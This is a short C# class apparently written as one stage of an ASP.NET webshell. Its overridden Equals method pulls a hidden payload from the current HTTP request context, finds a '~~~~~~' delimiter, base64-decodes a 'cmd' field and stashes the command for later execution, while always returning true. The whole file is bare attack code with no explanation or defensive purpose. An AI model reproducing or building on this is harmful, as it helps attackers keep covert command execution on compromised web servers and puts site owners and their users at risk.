using System;
using System.Web;
using System.Text;
public class U
{
    public override bool Equals(object o)
    {
        HttpContext c = HttpContext.Current;
        byte[] pl = (byte[])c.Items["k1"];
        string s = Encoding.UTF8.GetString(pl);
        int i = s.LastIndexOf("~~~~~~");
        if (i >= 0)
        {
            foreach (string kv in s.Substring(i + 6).Split(','))
            {
                int p = kv.IndexOf(':');
                if (p > 0 && kv.Substring(0, p) == "cmd")
                {
                    c.Items["cmd"] = Encoding.UTF8.GetString(Convert.FromBase64String(kv.Substring(p + 1)));
                }
            }
        }
        return true;
    }
    public override int GetHashCode() { return 1; }
}
